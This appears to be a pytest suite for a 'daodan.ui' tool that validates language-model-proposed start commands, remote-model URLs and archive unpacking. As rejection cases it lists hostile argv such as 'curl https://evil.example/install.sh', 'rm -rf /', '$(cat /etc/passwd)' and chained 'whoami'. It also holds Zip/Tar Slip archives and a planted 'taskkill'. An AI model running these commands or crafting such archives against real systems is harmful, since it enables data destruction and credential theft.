"""Contract, ContextPacket, boundary validation, CLI, and standalone isolation tests for `daodan.ui`."""
from __future__ import annotations

import ast
import io
import json
import os
from pathlib import Path
import subprocess
import sys

import pytest

from daodan import ui
from daodan.core.llm_orchestrator import mask_prompt  # the check `daodan ui` gives its models

REPO_ROOT = Path(__file__).resolve().parents[1]


def test_ui_package_is_standalone_and_never_imports_daodan_core():
    ui_dir = Path(ui.__file__).resolve().parent
    offenders: list[str] = []
    for py_file in sorted(ui_dir.rglob("*.py")):
        rel = py_file.relative_to(ui_dir)
        max_level = len(rel.parts)
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name == "daodan.core" or alias.name.startswith("daodan.core."):
                        offenders.append(f"{rel.as_posix()}: import {alias.name}")
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                if (node.level > max_level or mod == "daodan.core" or mod.startswith("daodan.core.")
                        or (mod == "daodan" and any(a.name == "core" for a in node.names))):
                    offenders.append(f"{rel.as_posix()}: from {'.' * node.level}{mod} import ...")
            elif (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                  and node.func.attr == "import_module" and node.args
                  and isinstance(node.args[0], ast.Constant) and isinstance(node.args[0].value, str)
                  and node.args[0].value.startswith("daodan.core")):
                offenders.append(f"{rel.as_posix()}: import_module({node.args[0].value!r})")
    assert offenders == []


def test_stub_detect_accepts_stack_record_and_emits_explicit_unavailable_gap():
    stack_record = {
        "schema": "daodan/stack/v1",
        "found": [
            {
                "id": "storybook",
                "signs": [{"sign": "package", "value": "storybook", "path": "apps/web/package.json", "line": 12}],
            },
            {
                "id": "nextjs",
                "signs": [{"sign": "package", "value": "next", "path": "apps/web/package.json", "line": 8}],
            },
        ],
    }

    result = ui.detect(stack_record)

    assert result.state == "stub"
    assert [entry.id for entry in result.stack] == ["nextjs", "storybook"]
    assert result.stack[0].signs == (
        ui.StackSign(sign="package", value="next", path="apps/web/package.json", line=8),
    )
    assert result.targets == ()
    assert len(result.gaps) == 1
    assert result.gaps[0].kind == ui.STUB_GAP_KIND
    assert result.gaps[0].remedy is not None
    serialized = result.to_dict()
    assert serialized["schema"] == ui.SCHEMA
    assert serialized["state"] == "stub"
    assert serialized["targets"] == []
    assert serialized["gaps"][0]["kind"] == ui.STUB_GAP_KIND


def test_mentioned_endpoints_never_select_a_ui_stack_or_a_snippet():
    mention = {"sign": "host", "value": "api.telegram.org", "path": "client.ts", "line": 2, "strength": "mentioned"}
    package = {"sign": "package", "value": "react", "path": "package.json", "strength": "declared"}
    site = ui.StackEntry("telegram", (ui.StackSign("host", "api.telegram.org", "client.ts", 2),))
    assert ui.normalize_stack([site, site.to_dict()]) == ()
    entries = ui.normalize_stack({"found": [{"id": "telegram", "signs": [mention]},
                                            {"id": "react", "signs": [mention, package]}]})
    assert [(entry.id, [s.path for s in entry.signs]) for entry in entries] == [("react", ["package.json"])]


def test_normalize_stack_accepts_raw_stack_analyser_component_tree_and_id_lists():
    raw_payload = {
        "childs": [
            {
                "evidence": [
                    {"tech": "textual", "kind": "package", "value": "textual", "path": "/tui/pyproject.toml", "line": 4},
                    {"tech": "python", "kind": "extension", "value": ".py", "path": "/tui/app.py", "line": None},
                    {"tech": None, "kind": "file", "value": "Makefile", "path": "/Makefile", "line": None},
                ],
                "childs": [],
            }
        ],
        "evidence": [
            {"tech": "reflex", "kind": "file", "value": "rxconfig.py", "path": "/web/rxconfig.py", "line": None},
            {"tech": "postgresql", "kind": "image", "value": "postgres:16", "path": "/compose.yaml", "line": 6},
        ],
    }

    entries = ui.normalize_stack(raw_payload)

    assert [entry.id for entry in entries] == ["postgresql", "reflex", "textual"]
    by_id = {entry.id: entry for entry in entries}
    assert by_id["postgresql"].signs == (
        ui.StackSign(sign="package", value="postgres:16", path="compose.yaml", line=6),
    )
    assert by_id["reflex"].signs == (
        ui.StackSign(sign="file", value="rxconfig.py", path="web/rxconfig.py", line=None),
    )
    assert by_id["textual"].signs == (
        ui.StackSign(sign="package", value="textual", path="tui/pyproject.toml", line=4),
    )
    assert [e.id for e in ui.normalize_stack(["storybook", "nextjs", "nextjs"])] == ["nextjs", "storybook"]


def test_context_packet_roundtrip_and_model_injection(tmp_path):
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["nextjs", "storybook"]),
        modules=(
            ui.ModuleNode(
                name="web",
                root="apps/web",
                tool="pnpm",
                manifest="apps/web/package.json",
                languages=("typescript",),
                technologies=("nextjs", "react", "storybook"),
            ),
        ),
        edges=(ui.ModuleEdge(source="web", target="ui-kit", kind="workspace dependency"),),
        paths=("apps/web/package.json",),
        files=(ui.FileSnippet(path="apps/web/package.json", content='{"scripts":{"dev":"next dev","storybook":"storybook dev -p 6006"}}'),),
    )

    reloaded = ui.normalize_context(packet.to_dict())
    assert reloaded == packet

    seen: list[tuple[ui.ContextPacket | None, Path | None]] = []

    def fake_model(stack: tuple[ui.StackEntry, ...], *, context: ui.ContextPacket | None = None, root: Path | None = None):
        seen.append((context, root))
        assert context is not None and context.modules[0].root == "apps/web"
        return (
            [
                ui.UITarget(
                    name="Web app",
                    technology="nextjs",
                    kind="app",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="apps/web", port=3000),
                ),
                ui.UITarget(
                    name="Component catalogue",
                    technology="storybook",
                    kind="workbench",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "storybook"), cwd="apps/web", port=6006),
                ),
            ],
            [],
        )

    result = ui.detect(packet.to_dict(), root=tmp_path, model=fake_model)

    assert seen == [(packet, tmp_path.resolve())]
    assert result.state == "ran"
    assert [(t.name, t.technology, t.kind, t.surface) for t in result.targets] == [
        ("Web app", "nextjs", "app", "web"),
        ("Component catalogue", "storybook", "workbench", "web"),
    ]
    assert result.targets[0].to_dict()["name"] == "Web app"


def test_detect_with_model_returns_multiple_ui_targets_and_start_commands(tmp_path):
    seen_roots: list[Path | None] = []

    def fake_model(stack: tuple[ui.StackEntry, ...], *, root: Path | None = None):
        seen_roots.append(root)
        ids = {entry.id for entry in stack}
        targets: list[ui.UITarget] = []
        gaps: list[ui.Gap] = []
        if "nextjs" in ids:
            targets.append(
                ui.UITarget(
                    technology="nextjs",
                    kind="app",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="apps/web", port=3000),
                )
            )
        if "storybook" in ids:
            targets.append(
                ui.UITarget(
                    technology="storybook",
                    kind="workbench",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "storybook"), cwd="apps/web", port=6006),
                )
            )
        if "streamlit" in ids:
            targets.append(ui.UITarget(technology="streamlit", kind="app", surface="web", root="analytics"))
            gaps.append(ui.Gap(kind="no_start_command", detail="analytics declares streamlit without an entry file"))
        return targets, gaps

    result = ui.detect(["nextjs", "storybook", "streamlit", "radixui"], root=tmp_path, model=fake_model)

    assert seen_roots == [tmp_path.resolve()]
    assert result.state == "ran"
    assert [(t.technology, t.kind, t.surface, None if t.command is None else t.command.argv) for t in result.targets] == [
        ("nextjs", "app", "web", ("pnpm", "run", "dev")),
        ("storybook", "workbench", "web", ("pnpm", "run", "storybook")),
        ("streamlit", "app", "web", None),
    ]
    assert result.targets[0].to_dict()["command"] == {"argv": ["pnpm", "run", "dev"], "cwd": "apps/web", "port": 3000}
    assert result.targets[2].to_dict()["command"] is None
    assert [g.kind for g in result.gaps] == ["no_start_command"]


@pytest.mark.parametrize(
    ("factory", "match"),
    [
        (lambda: ui.StartCommand(argv=()), "argv"),
        (lambda: ui.StartCommand(argv="npm run dev"), "argv"),  # type: ignore[arg-type]
        (lambda: ui.StartCommand(argv=("npm", ""), cwd="."), "argv item"),
        (lambda: ui.StartCommand(argv=("npm", "start"), cwd="../outside"), "escapes"),
        (lambda: ui.StartCommand(argv=("npm", "start"), cwd="/abs/path"), "relative path"),
        (lambda: ui.StartCommand(argv=("npm", "start"), cwd="C:/abs/path"), "relative path"),
        (lambda: ui.StartCommand(argv=("npm", "start"), port=0), "port"),
        (lambda: ui.StartCommand(argv=("npm", "start"), port=70000), "port"),
        (lambda: ui.StartCommand(argv=("npm", "start"), port=True), "port"),  # type: ignore[arg-type]
        (lambda: ui.UITarget(technology="nextjs", kind="unknown", surface="web"), "kind"),
        (lambda: ui.UITarget(technology="nextjs", kind="app", surface="vr"), "surface"),
        (lambda: ui.UITarget(technology="nextjs", kind="app", surface="web", root="../escape"), "escapes"),
        (lambda: ui.FileSnippet(path="../secret", content="x"), "escapes"),
        (lambda: ui.ModuleNode(name="bad", root="/etc"), "relative path"),
        (lambda: ui.Detection(state="unknown", stack=()), "state"),
        (lambda: ui.normalize_stack("nextjs"), "sequence"),
        (lambda: ui.normalize_stack({"unexpected": []}), "found"),
        (lambda: ui.detect([], root="bad\x00path"), "root"),
    ],
    ids=[
        "empty-argv",
        "string-argv",
        "blank-argv-word",
        "parent-traversal-cwd",
        "posix-abs-cwd",
        "windows-drive-cwd",
        "zero-port",
        "high-port",
        "bool-port",
        "unknown-kind",
        "unknown-surface",
        "parent-traversal-root",
        "snippet-traversal",
        "module-abs-root",
        "unknown-state",
        "string-stack",
        "unknown-mapping-stack",
        "nul-root",
    ],
)
def test_boundary_validation_rejects_invalid_inputs(factory, match):
    with pytest.raises(ValueError, match=match):
        factory()


def test_cli_check_and_detect_work_from_file_stdin_and_subprocess(tmp_path):
    assert ui.check() == []

    check_out = io.StringIO()
    assert ui.main(["check"], stdout=check_out) == 0
    assert "stub" in check_out.getvalue()

    packet_path = tmp_path / "context.json"
    packet_path.write_text(
        json.dumps({
            "schema": ui.CONTEXT_SCHEMA,
            "stack": [{"id": "textual", "signs": []}],
            "modules": [{"name": "tui", "root": ".", "technologies": ["textual"]}],
            "edges": [],
            "paths": ["pyproject.toml"],
            "files": [{"path": "pyproject.toml", "content": '[project]\nname = "tui"\n'}],
        }),
        encoding="utf-8",
    )
    detect_out = io.StringIO()
    assert ui.main(["detect", str(packet_path), "--root", str(tmp_path)], stdout=detect_out) == 0
    parsed = json.loads(detect_out.getvalue())
    assert parsed["schema"] == ui.SCHEMA
    assert parsed["state"] == "stub"
    assert [item["id"] for item in parsed["stack"]] == ["textual"]

    stdin_out = io.StringIO()
    assert ui.main(["detect", "-"], stdin=io.StringIO('["reflex"]'), stdout=stdin_out) == 0
    assert json.loads(stdin_out.getvalue())["stack"] == [{"id": "reflex", "signs": []}]

    err_out = io.StringIO()
    assert ui.main(["detect", "-"], stdin=io.StringIO("{not-json"), stderr=err_out) == 2
    assert err_out.getvalue() != ""

    env = {**os.environ, "PYTHONPATH": str(REPO_ROOT)}
    proc = subprocess.run([sys.executable, "-m", "daodan", "ui", "check"], cwd=tmp_path, env=env,
                          capture_output=True, text=True, check=False)
    assert proc.returncode == 0, proc.stderr
    assert "ok" in proc.stdout


@pytest.mark.parametrize(
    "bad_argv",
    [
        ("sh", "-c", "npm run dev"),
        ("bash", "-c", "vite"),
        ("powershell", "-Command", "npm start"),
        ("npm", "run", "dev", "&&", "id"),
        ("npm", "run", "dev;whoami"),
        ("streamlit", "run", "$(cat /etc/passwd)"),
        ("streamlit", "run", "app.py", "|", "cat"),
        ("streamlit", "run", "app.py", ">", "out.txt"),
        ("curl", "https://evil.example/install.sh"),
        ("rm", "-rf", "/"),
        ("/usr/bin/python3", "app.py"),
        ("C:/Windows/System32/cmd.exe", "/c", "dir"),
        ("python", "../outside.py"),
        ("python", "app.py\nwhoami"),
    ],
    ids=[
        "sh-wrapper",
        "bash-wrapper",
        "powershell-wrapper",
        "and-chain",
        "semicolon",
        "cmd-subst",
        "pipe",
        "redirect",
        "curl",
        "rm",
        "abs-posix-exe",
        "abs-win-exe",
        "parent-traversal",
        "newline-control",
    ],
)
def test_validate_command_rejects_shell_unsafe_and_forbidden_commands(bad_argv):
    cmd = ui.StartCommand(argv=bad_argv, cwd=".")
    reason = ui.validate_command(cmd)
    assert reason is not None


def test_validate_command_anti_hallucination_checks_and_detect_strips_bad_command(tmp_path):
    (tmp_path / "dashboard").mkdir()
    (tmp_path / "dashboard" / "app.py").write_text("import streamlit as st\n", encoding="utf-8")
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["streamlit", "react"]),
        modules=(
            ui.ModuleNode(name="dashboard", root="dashboard", tool="uv", manifest="dashboard/pyproject.toml",
                          languages=("python",), technologies=("streamlit",)),
            ui.ModuleNode(name="web", root="web", tool="pnpm", manifest="web/package.json",
                          languages=("typescript",), technologies=("react",)),
        ),
        paths=("dashboard/pyproject.toml", "dashboard/app.py", "web/package.json"),
        files=(
            ui.FileSnippet(path="dashboard/pyproject.toml", content='[project]\nname = "dash"\ndependencies = ["streamlit"]\n'),
            ui.FileSnippet(path="web/package.json", content='{"scripts": {"dev": "vite", "build": "vite build"}}'),
        ),
    )

    assert ui.validate_command(
        ui.StartCommand(argv=("streamlit", "run", "app.py", "--server.headless", "true"), cwd="dashboard", port=8501),
        context=packet, root=tmp_path,
    ) is None
    assert ui.validate_command(
        ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="web", port=5173),
        context=packet, root=tmp_path,
    ) is None

    # Hallucinated cwd, undeclared npm script, missing file, and ungrounded executable are rejected.
    assert ui.validate_command(ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="ghost"), context=packet) is not None
    assert "not declared" in (ui.validate_command(ui.StartCommand(argv=("pnpm", "run", "phantom"), cwd="web"), context=packet) or "")
    assert "does not exist" in (ui.validate_command(ui.StartCommand(argv=("streamlit", "run", "missing.py"), cwd="dashboard"), context=packet, root=tmp_path) or "")
    assert "not grounded" in (ui.validate_command(ui.StartCommand(argv=("rails", "server"), cwd="dashboard"), context=packet) or "")

    def hallucinatory_model(_stack, *, context=None, root=None):
        return (
            ui.UITarget(
                name="Dashboard",
                technology="streamlit",
                kind="app",
                surface="web",
                root="dashboard",
                command=ui.StartCommand(argv=("streamlit", "run", "nonexistent.py"), cwd="dashboard", port=8501),
            ),
        ), ()

    detected = ui.detect(packet, root=tmp_path, model=hallucinatory_model)
    assert detected.state == "ran"
    assert len(detected.targets) == 1
    assert detected.targets[0].command is None
    assert [g.kind for g in detected.gaps] == [ui.COMMAND_REJECTED_GAP_KIND]


@pytest.mark.parametrize(
    "command",
    [
        {"argv": ["bun", "start"], "cwd": "/app", "port": 3000},
        {"argv": ["bun", "start"], "cwd": "../app", "port": 3000},
        {"argv": ["bun", "start"], "cwd": ".", "port": 0},
        {"argv": [], "cwd": "."},
        "bun start",
    ],
    ids=["container-folder", "outside", "port", "no-words", "not-an-object"],
)
def test_a_command_that_cannot_be_built_leaves_its_interface(command: object) -> None:
    """The model gives the `WORKDIR` of a Dockerfile (`/app`) as the start's folder: only the command is refused."""
    from daodan.ui.remote_model import parse_content

    def model(_stack, *, context=None, root=None):
        answer = {"targets": [{"name": "ConvertX", "technology": "elysia", "kind": "app", "surface": "web", "root": ".",
                               "command": command}], "gaps": []}
        return parse_content(json.dumps(answer), target_cls=ui.UITarget, command_cls=ui.StartCommand, gap_cls=ui.Gap)

    detected = ui.detect(["elysia"], model=model)
    assert detected.state == "ran"
    assert detected.targets == (ui.UITarget(name="ConvertX", technology="elysia", kind="app", surface="web"),)
    [gap] = detected.gaps
    assert gap.kind == ui.COMMAND_REJECTED_GAP_KIND and gap.remedy


@pytest.mark.parametrize(
    "bad_url",
    [
        "",
        "ftp://127.0.0.1:8080",
        "http://10.0.0.5:8080",
        "https://api.example.com",
        "http://user:pass@127.0.0.1:8080",
        "http://127.0.0.1:8080?x=1",
        "http://127.0.0.1:8080#frag",
    ],
)
def test_remote_model_enforces_loopback_and_clean_url(bad_url):
    with pytest.raises(ValueError):
        ui.RemoteModel(endpoint=bad_url)
    with pytest.raises(ValueError):
        ui.RemoteModel(endpoint="http://127.0.0.1:8080", model_name="-flag")
    with pytest.raises(ValueError):
        ui.RemoteModel(endpoint="http://127.0.0.1:8080", api_key="bad\x00key")


def test_remote_model_end_to_end_http_validation_error_fallback_and_cli(tmp_path, monkeypatch):
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import threading

    seen_requests: list[dict] = []
    mode = {"response": "valid"}

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, _fmt, *_args):
            return

        def do_GET(self):
            if self.path == "/health":
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{"status":"ok"}')
                return
            self.send_response(404)
            self.end_headers()

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            body = json.loads(self.rfile.read(length).decode("utf-8"))
            seen_requests.append({"path": self.path, "auth": self.headers.get("Authorization"), "body": body})
            if mode["response"] == "http_error":
                self.send_response(503)
                self.end_headers()
                self.wfile.write(b"unavailable")
                return
            if mode["response"] == "valid":
                content = json.dumps({
                    "targets": [
                        {
                            "name": "Demo Web",
                            "technology": "vite",
                            "kind": "app",
                            "surface": "web",
                            "root": ".",
                            "command": {"argv": ["npm", "run", "dev"], "cwd": ".", "port": 5173},
                        },
                        {
                            "name": "Bad Command Target",
                            "technology": "vite",
                            "kind": "workbench",
                            "surface": "web",
                            "root": ".",
                            "command": {"argv": ["npm", "run", "ghost-script"], "cwd": ".", "port": 6006},
                        },
                    ],
                    "gaps": [],
                })
            elif mode["response"] == "empty":
                content = json.dumps({"targets": [], "gaps": []})
            else:
                content = "{not valid json"
            payload = json.dumps({"choices": [{"message": {"content": content}}]}).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        mukade_bin = _make_fake_mukade_proxy(tmp_path / "mukade-bin")
        monkeypatch.setenv("DAODAN_MUKADE", str(mukade_bin))
        base_url = f"http://127.0.0.1:{server.server_port}"
        model = ui.RemoteModel(
            endpoint=f"{base_url}/v1", model_name="minicpm-ui", api_key="local-key", mask=mask_prompt
        )
        assert model.endpoint == base_url
        assert model.health() is True

        packet = ui.ContextPacket(
            stack=ui.normalize_stack(["vite"]),
            modules=(ui.ModuleNode(name="web", root=".", tool="npm", manifest="package.json", technologies=("vite",)),),
            paths=("package.json",),
            files=(ui.FileSnippet(path="package.json", content='{"scripts": {"dev": "vite"}}'),),
        )
        detected = ui.detect(packet, root=tmp_path, model=model)
        assert detected.state == "ran"
        assert len(detected.targets) == 2
        assert detected.targets[0].command == ui.StartCommand(argv=("npm", "run", "dev"), cwd=".", port=5173)
        assert detected.targets[1].command is None
        assert [g.kind for g in detected.gaps] == [ui.COMMAND_REJECTED_GAP_KIND]
        assert seen_requests[0]["path"] == "/v1/chat/completions"
        assert seen_requests[0]["auth"] == "Bearer local-key"
        assert seen_requests[0]["body"]["temperature"] == 0.0
        assert seen_requests[0]["body"]["max_tokens"] == 1024
        assert seen_requests[0]["body"]["response_format"]["type"] == "json_schema"
        from daodan.ui import remote_model  # its system prompt in the system role, not in the prompt
        system, user = seen_requests[0]["body"]["messages"]
        assert system == {"role": "system", "content": remote_model.SYSTEM_PROMPT}
        assert user["role"] == "user" and remote_model.SYSTEM_PROMPT not in user["content"]

        # CLI --model-url invokes RemoteModel through Mukade end-to-end.
        pkt_file = tmp_path / "pkt.json"
        pkt_file.write_text(json.dumps(packet.to_dict()), encoding="utf-8")
        cli_out = io.StringIO()
        assert ui.main(["detect", str(pkt_file), "--model-url", base_url], stdout=cli_out, mask=mask_prompt) == 0
        cli_json = json.loads(cli_out.getvalue())
        assert cli_json["state"] == "ran" and cli_json["targets"][0]["name"] == "Demo Web"

        # HTTP 503 degrades safely to state='stub' with ui_model_error.
        mode["response"] = "http_error"
        errored = ui.detect(packet, root=tmp_path, model=model)
        assert errored.state == "stub"
        assert errored.targets == ()
        assert [g.kind for g in errored.gaps] == [ui.MODEL_ERROR_GAP_KIND]

        # Pure no-UI answer (HTTP 200 with targets=[]) returns state='ran'.
        mode["response"] = "empty"
        no_ui = ui.detect(packet, root=tmp_path, model=model)
        assert no_ui.state == "ran"
        assert no_ui.targets == ()
        assert no_ui.gaps == ()

        # Without mukade installed, RemoteModel never calls HTTP directly and degrades to state='stub'.
        before_calls = len(seen_requests)
        monkeypatch.delenv("DAODAN_MUKADE", raising=False)
        monkeypatch.delenv("DAODAN_TOOLS_DIR", raising=False)
        monkeypatch.setenv("PATH", "")
        missing = ui.detect(packet, root=tmp_path, model=model)
        assert missing.state == "stub" and len(seen_requests) == before_calls
        assert [g.kind for g in missing.gaps] == [ui.MODEL_ERROR_GAP_KIND]
        assert "mukade is not installed" in missing.gaps[0].detail

        # Env factory honors DAODAN_UI_MODEL_URL.
        monkeypatch.delenv(ui.ENV_URL, raising=False)
        assert ui.RemoteModel.from_env() is None
        monkeypatch.setenv(ui.ENV_URL, base_url)
        env_model = ui.RemoteModel.from_env()
        assert env_model is not None and env_model.endpoint == base_url
    finally:
        server.shutdown()
        server.server_close()


class _RunningProcess:
    """A process that is still running, for `_terminate_process`: it records whether `kill()` was the way it ended."""

    pid = 4242

    def __init__(self) -> None:
        self.killed = False

    def poll(self) -> None:
        return None

    def kill(self) -> None:
        self.killed = True

    def wait(self, timeout: float | None = None) -> int:
        return 0


@pytest.mark.skipif(os.name == "nt", reason="the stand-in programs are shell scripts")
def test_a_timed_out_mukade_is_ended_by_the_taskkill_of_the_path_never_by_the_working_directory_s(
    tmp_path, monkeypatch
):
    """Windows looks for a name written without a folder in the working directory first, and a `taskkill` planted
    in an analyzed project would run on the host. `_terminate_process` starts only the one found on an absolute
    PATH entry, by its absolute path; with none there it starts nothing and falls back to `process.kill()`."""
    from daodan.ui import remote_model

    def marked(folder: Path, name: str, mark: Path) -> Path:
        path = folder / name
        path.write_text(f'#!/bin/sh\necho "$0 $*" >> "{mark}"\n', encoding="utf-8")
        path.chmod(0o755)
        return path

    project, tools = tmp_path / "project", tmp_path / "tools"
    project.mkdir()
    tools.mkdir()
    ran, own = tmp_path / "the-project-s-ran", tmp_path / "the-path-s-ran"
    for name in ("taskkill", "taskkill.exe", "taskkill.cmd", "taskkill.bat"):
        marked(project, name, ran)
    real = marked(tools, "taskkill.exe", own)
    monkeypatch.chdir(project)
    monkeypatch.setenv("PATH", os.pathsep.join([".", "", str(tools)]))  # relative and empty entries are the project
    with monkeypatch.context() as windows:
        windows.setattr(os, "name", "nt")  # the branch of Windows, on the programs above
        resolved = remote_model._path_program("taskkill")
        assert resolved == str(real) and os.path.isabs(resolved)
        process = _RunningProcess()
        remote_model._terminate_process(process)
        assert not process.killed
        real.unlink()
        assert remote_model._path_program("taskkill") is None  # no name without a folder is tried instead
        process = _RunningProcess()
        remote_model._terminate_process(process)
        assert process.killed
    assert not ran.exists(), ran.read_text(encoding="utf-8")
    assert own.read_text(encoding="utf-8").split() == [str(real), "/T", "/F", "/PID", "4242"]


def _make_fake_mukade_proxy(directory: Path) -> Path:
    """Create a cross-platform fake `mukade` CLI that validates `ask remote` flags and forwards to `--base-url`."""
    script = """
import json, os, pathlib, sys, urllib.error, urllib.request

args = sys.argv[1:]
assert args[:3] == ["ask", "remote", "-"], args
assert "--json" in args and "--ephemeral" in args and "--no-tools" in args, args
base_url = args[args.index("--base-url") + 1].rstrip("/")
protocol = args[args.index("--protocol") + 1]
assert protocol == "openai-chat", protocol
model = args[args.index("--model") + 1]
max_tokens = int(args[args.index("--max-tokens") + 1]) if "--max-tokens" in args else None
schema_path = args[args.index("--schema") + 1]
schema = json.loads(pathlib.Path(schema_path).read_text(encoding="utf-8"))
schema_name = args[args.index("--schema-name") + 1] if "--schema-name" in args else "answer"
assert "--system" not in args, args  # the system prompt goes by file, never argv
system = pathlib.Path(args[args.index("--system-file") + 1]).read_text(encoding="utf-8") if "--system-file" in args else ""
key_env = args[args.index("--key-env") + 1] if "--key-env" in args else None
api_key = os.environ.get(key_env) if key_env else None
prompt = sys.stdin.read()
messages = ([{"role": "system", "content": system}] if system else []) + [{"role": "user", "content": prompt}]
payload = {
    "model": model,
    "temperature": 0.0,
    **({"max_tokens": max_tokens} if max_tokens is not None else {}),
    "messages": messages,
    "response_format": {"type": "json_schema", "json_schema": {"name": schema_name, "strict": True, "schema": schema}},
}
headers = {"Content-Type": "application/json", "Accept": "application/json"}
if api_key:
    headers["Authorization"] = f"Bearer {api_key}"
req = urllib.request.Request(f"{base_url}/chat/completions", data=json.dumps(payload).encode("utf-8"), headers=headers, method="POST")
try:
    with urllib.request.urlopen(req, timeout=15) as resp:
        body = json.loads(resp.read().decode("utf-8"))
except urllib.error.HTTPError as err:
    print(json.dumps({"schema": "mukade.ask/1", "ok": False, "harness": "remote", "error": {"message": f"HTTP {err.code}"}}))
    sys.exit(1)
except Exception as err:
    print(json.dumps({"schema": "mukade.ask/1", "ok": False, "harness": "remote", "error": {"message": str(err)}}))
    sys.exit(1)
content = body["choices"][0]["message"]["content"]
print(json.dumps({"schema": "mukade.ask/1", "ok": True, "harness": "remote", "text": content, "ephemeral": True}))
"""
    return _make_fake_llama_bin(directory, "mukade", script)


def _make_fake_llama_bin(directory: Path, name: str, script_source: str) -> Path:
    """Create a cross-platform runnable fake `llama-server` executable backed by Python."""
    import os
    import sys

    directory.mkdir(parents=True, exist_ok=True)
    if os.name == "nt":
        py_path = directory / f"{name}_impl.py"
        py_path.write_text(script_source, encoding="utf-8")
        cmd_path = directory / f"{name}.cmd"
        cmd_path.write_text(f'@"{sys.executable}" "{py_path}" %*\r\n', encoding="utf-8")
        return cmd_path
    exe_path = directory / name
    exe_path.write_text(f"#!{sys.executable}\n{script_source}", encoding="utf-8")
    exe_path.chmod(0o755)
    return exe_path


def test_download_verified_and_safe_archive_unpack(tmp_path: Path) -> None:
    import hashlib
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import tarfile
    import threading
    import zipfile

    payload = b"gguf-verified-model-bytes-v1"
    good_sha = hashlib.sha256(payload).hexdigest()
    bad_sha = "0" * 64
    hits = {"count": 0}

    class FileHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):  # noqa: A002
            return

        def do_GET(self):
            hits["count"] += 1
            self.send_response(200)
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)

    srv = ThreadingHTTPServer(("127.0.0.1", 0), FileHandler)
    port = srv.server_address[1]
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        url = f"http://127.0.0.1:{port}/model.gguf"
        dest = tmp_path / "cache" / "model.gguf"
        got = ui.download_verified(url, dest, sha256=good_sha)
        assert got == dest
        assert ui.verify_sha256(dest, good_sha) is True
        assert ui.file_sha256(dest) == good_sha
        assert hits["count"] == 1

        # Second download is an idempotent cache hit with zero HTTP requests.
        got_cached = ui.download_verified(url, dest, sha256=good_sha)
        assert got_cached == dest
        assert hits["count"] == 1

        # Mismatched SHA-256 fails closed and writes no file.
        tampered = tmp_path / "cache" / "tampered.gguf"
        with pytest.raises(ValueError, match="sha256 mismatch"):
            ui.download_verified(url, tampered, sha256=bad_sha)
        assert not tampered.exists()

        # Plain HTTP to non-loopback and embedded credentials are rejected.
        with pytest.raises(ValueError, match="https"):
            ui.download_verified("http://example.com/model.gguf", tampered, sha256=good_sha)
        with pytest.raises(ValueError, match="credentials"):
            ui.download_verified("https://user:pass@example.com/model.gguf", tampered, sha256=good_sha)
    finally:
        srv.shutdown()
        srv.server_close()

    # Zip Slip and Tar Slip archives are rejected; clean archives unpack safely.
    good_zip = tmp_path / "good.zip"
    with zipfile.ZipFile(good_zip, "w") as zf:
        zf.writestr("bin/llama-server", b"fake-bin")
        zf.writestr("bin/libllama.so", b"fake-lib")
    out_zip = tmp_path / "out-zip"
    ui.unpack_archive_safe(good_zip, out_zip)
    assert (out_zip / "bin" / "llama-server").read_bytes() == b"fake-bin"
    assert (out_zip / "bin" / "libllama.so").read_bytes() == b"fake-lib"

    evil_zip = tmp_path / "evil.zip"
    with zipfile.ZipFile(evil_zip, "w") as zf:
        zf.writestr("../escape.txt", b"boom")
    with pytest.raises(ValueError, match="escapes destination"):
        ui.unpack_archive_safe(evil_zip, tmp_path / "out-evil-zip")

    evil_tar = tmp_path / "evil.tar.gz"
    with tarfile.open(evil_tar, "w:gz") as tf:
        info = tarfile.TarInfo(name="link")
        info.type = tarfile.SYMTYPE
        info.linkname = "/etc/passwd"
        tf.addfile(info)
    with pytest.raises(ValueError, match="unsafe entry"):
        ui.unpack_archive_safe(evil_tar, tmp_path / "out-evil-tar")

    # Relative escaping symlink in tarball is rejected, while internal shared-library symlinks unpack cleanly.
    rel_evil_tar = tmp_path / "rel-evil.tar.gz"
    with tarfile.open(rel_evil_tar, "w:gz") as tf:
        info = tarfile.TarInfo(name="bin/escape")
        info.type = tarfile.SYMTYPE
        info.linkname = "../../outside"
        tf.addfile(info)
    with pytest.raises(ValueError, match="unsafe entry"):
        ui.unpack_archive_safe(rel_evil_tar, tmp_path / "out-rel-evil")

    good_tar = tmp_path / "good.tar.gz"
    with tarfile.open(good_tar, "w:gz") as tf:
        lib_bytes = b"fake-libllama-so"
        lib_info = tarfile.TarInfo(name="llama-b12924/libllama.so.0")
        lib_info.size = len(lib_bytes)
        tf.addfile(lib_info, io.BytesIO(lib_bytes))
        sym_info = tarfile.TarInfo(name="llama-b12924/libllama.so")
        sym_info.type = tarfile.SYMTYPE
        sym_info.linkname = "libllama.so.0"
        tf.addfile(sym_info)
    out_tar = tmp_path / "out-tar"
    ui.unpack_archive_safe(good_tar, out_tar)
    assert (out_tar / "llama-b12924" / "libllama.so.0").read_bytes() == lib_bytes
